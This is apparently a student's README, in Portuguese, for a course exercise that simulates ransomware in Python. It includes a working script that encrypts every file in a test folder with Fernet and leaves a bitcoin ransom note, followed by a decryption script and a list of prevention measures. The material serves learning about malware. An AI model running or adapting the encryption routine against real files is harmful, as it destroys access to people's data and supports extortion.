# Simulação de Ransomware e Keylogger com Python

## Sobre o projeto

Este repositório reúne as atividades práticas desenvolvidas durante o desafio da [DIO](https://www.dio.me/), com o objetivo de compreender o funcionamento de ameaças digitais por meio de simulações educacionais utilizando Python.

O projeto aborda dois tipos de malware:

- **Ransomware:** simulação de criptografia de arquivos e criação de uma mensagem de resgate.
- **Keylogger:** estudo do funcionamento da captura de teclas em ambiente controlado.

As atividades têm finalidade exclusivamente educacional e são realizadas utilizando arquivos de teste e informações fictícias.

## Objetivos

- Compreender o funcionamento de um ransomware.
- Conhecer a biblioteca de criptografia Fernet do Python.
- Criar scripts para simular a criptografia e descriptografia de arquivos.
- Entender como funciona a captura de teclas por um keylogger.
- Identificar riscos e medidas de prevenção contra malwares.
- Documentar os experimentos e conhecimentos adquiridos durante as aulas.

## Ambiente utilizado

| Recurso | Descrição |
|---|---|
| Sistema operacional | Windows 11 |
| Linguagem | Python |
| Biblioteca | Cryptography |
| Ferramenta | Editor de código Python |

---

# 1. Ransomware

## Aula 1 — Construindo nosso ambiente

A primeira etapa consistiu na criação da estrutura de diretórios e dos arquivos que seriam utilizados na simulação do ransomware.

Foi criada uma pasta principal chamada `Malware`. Dentro dela, foi criada a pasta `test_files`, destinada a armazenar os arquivos fictícios que seriam utilizados nos testes.

### Estrutura inicial

```text
Malware/
│
└── test_files/
    ├── senhas.txt
    └── dados_confidenciais.txt
```

### Arquivos de teste

- `senhas.txt`: arquivo contendo algumas senhas fictícias para exemplificar informações que poderiam ser encontradas em um computador.
- `dados_confidenciais.txt`: arquivo com informações fictícias, representando dados de uma possível vítima.

Os arquivos foram criados exclusivamente para os experimentos, sem utilização de informações pessoais ou dados reais.

## Aula 2 — Criando as funções do ransomware

Após preparar o ambiente, foi criado o arquivo `ransomware.py` dentro da pasta principal `Malware`.

O objetivo foi desenvolver um script em Python capaz de gerar uma chave criptográfica, localizar os arquivos de teste, criptografar seu conteúdo e criar uma mensagem simulada de resgate.

### Código desenvolvido na aula

```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados! \n")
        f.write("Envie 1 bitcoin para o endereço X e envia o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")

    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)

    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

### Entendendo as funções

| Função | Finalidade |
|---|---|
| `gerar_chave()` | Gera uma chave Fernet e salva no arquivo `chave.key`. |
| `carregar_chave()` | Lê a chave criptográfica armazenada. |
| `criptografar_arquivo()` | Lê o conteúdo de um arquivo, criptografa e grava o conteúdo criptografado. |
| `encontrar_arquivos()` | Percorre o diretório informado e identifica os arquivos que serão utilizados na simulação. |
| `criar_mensagem_resgate()` | Cria um arquivo de texto com uma mensagem fictícia de resgate. |
| `main()` | Organiza e executa as etapas da simulação. |

### Bibliotecas utilizadas

**Cryptography — Fernet**

A biblioteca `cryptography` fornece recursos de criptografia para Python. Neste exercício, foi utilizado o módulo Fernet, que implementa criptografia simétrica autenticada.

A chave gerada é necessária para descriptografar os arquivos posteriormente.

**OS**

O módulo `os` foi utilizado para percorrer diretórios, localizar arquivos e montar seus caminhos.

## Aula 3 — Executando o script e criptografando os arquivos

Após desenvolver as funções do ransomware, foi realizada a execução do script pelo terminal do Python.

### Comando utilizado

```powershell
python .\ransomware.py
```

### Funcionamento

Durante a execução, o script realiza as seguintes operações:

1. Gera uma chave de criptografia utilizando Fernet.
2. Salva a chave no arquivo `chave.key`.
3. Localiza os arquivos presentes no diretório `test_files`.
4. Criptografa o conteúdo dos arquivos `senhas.txt` e `dados_confidenciais.txt`.
5. Cria o arquivo `LEIA ISSO.txt` com uma mensagem fictícia de resgate.

### Arquivos gerados

| Arquivo | Descrição |
|---|---|
| `chave.key` | Armazena a chave criptográfica necessária para a descriptografia. |
| `senhas.txt` | Arquivo de teste cujo conteúdo foi criptografado. |
| `dados_confidenciais.txt` | Arquivo de teste cujo conteúdo foi criptografado. |
| `LEIA ISSO.txt` | Mensagem simulada de resgate. |

### Entendendo o resultado

O exercício demonstra como um ransomware pode tornar arquivos inacessíveis por meio da criptografia e apresentar uma mensagem exigindo pagamento para supostamente recuperar os dados.

A chave `chave.key` é essencial para a recuperação dos arquivos neste experimento.

## Aula 4 — Descriptografando os arquivos

Depois de realizar a criptografia, foi desenvolvido um segundo script, chamado `descriptografar.py`, dentro da pasta principal `Malware`.

O objetivo desta etapa é utilizar a chave criptográfica gerada anteriormente para reverter a criptografia e restaurar os arquivos ao seu conteúdo original.

### Código desenvolvido na aula

```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)

    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")

    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)

    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```

### Entendendo as funções

| Função | Finalidade |
|---|---|
| `carregar_chave()` | Abre e carrega a chave armazenada em `chave.key`. |
| `descriptografar_arquivo()` | Utiliza Fernet para descriptografar o conteúdo de um arquivo. |
| `encontrar_arquivos()` | Percorre o diretório `test_files` e localiza os arquivos que serão restaurados. |
| `main()` | Carrega a chave, percorre os arquivos encontrados e executa a descriptografia. |

### Executando a descriptografia

Para iniciar o processo de recuperação, foi utilizado o seguinte comando no terminal do Windows 11:

```powershell
python .\descriptografar.py
```

### Funcionamento da recuperação

O script executa as seguintes operações:

1. Carrega a chave criptográfica armazenada em `chave.key`.
2. Localiza os arquivos dentro de `test_files`.
3. Lê o conteúdo criptografado de cada arquivo.
4. Aplica a chave Fernet para descriptografar os dados.
5. Grava novamente o conteúdo original nos arquivos.

Se a chave utilizada for a mesma da criptografia e os arquivos estiverem íntegros, os dados poderão ser recuperados.

### Resultado esperado

Após a descriptografia, os arquivos `senhas.txt` e `dados_confidenciais.txt` voltam a apresentar o conteúdo original utilizado antes da criptografia.

O terminal também apresenta a mensagem:

```text
Arquivos restaurados com sucesso
```

### Cuidados importantes

- A chave `chave.key` deve ser preservada durante todo o processo.
- A descriptografia deve utilizar a mesma chave gerada na etapa de criptografia.
- Não execute novamente o script de criptografia antes de preservar os arquivos e a chave da execução anterior.
- Os testes devem ser realizados somente com arquivos fictícios ou cópias.

---

# 2. Keylogger

Esta seção será preenchida conforme o avanço das aulas, documentando os conceitos, códigos utilizados, funcionamento e cuidados de segurança.

---

# 3. Medidas de prevenção e defesa

As atividades também permitem compreender a importância de medidas de proteção contra ameaças digitais.

Entre as principais medidas estão:

- **Antivírus e proteção de endpoints:** identificação e bloqueio de atividades maliciosas.
- **Firewall:** controle das conexões de entrada e saída.
- **Backups:** manutenção de cópias de segurança para recuperação de arquivos.
- **Atualizações:** correção de vulnerabilidades em sistemas e aplicativos.
- **Princípio do menor privilégio:** limitar permissões de usuários e programas.
- **Sandboxing:** execução de arquivos suspeitos em ambientes isolados.
- **Conscientização:** atenção a anexos, links e arquivos de origem desconhecida.

---

# 4. Conclusão

Este projeto tem como finalidade consolidar os conhecimentos adquiridos durante as aulas da DIO, utilizando Python para compreender, de maneira prática e controlada, o funcionamento de ameaças digitais.

As atividades serão documentadas progressivamente, incluindo códigos, explicações, resultados e capturas de tela dos experimentos.

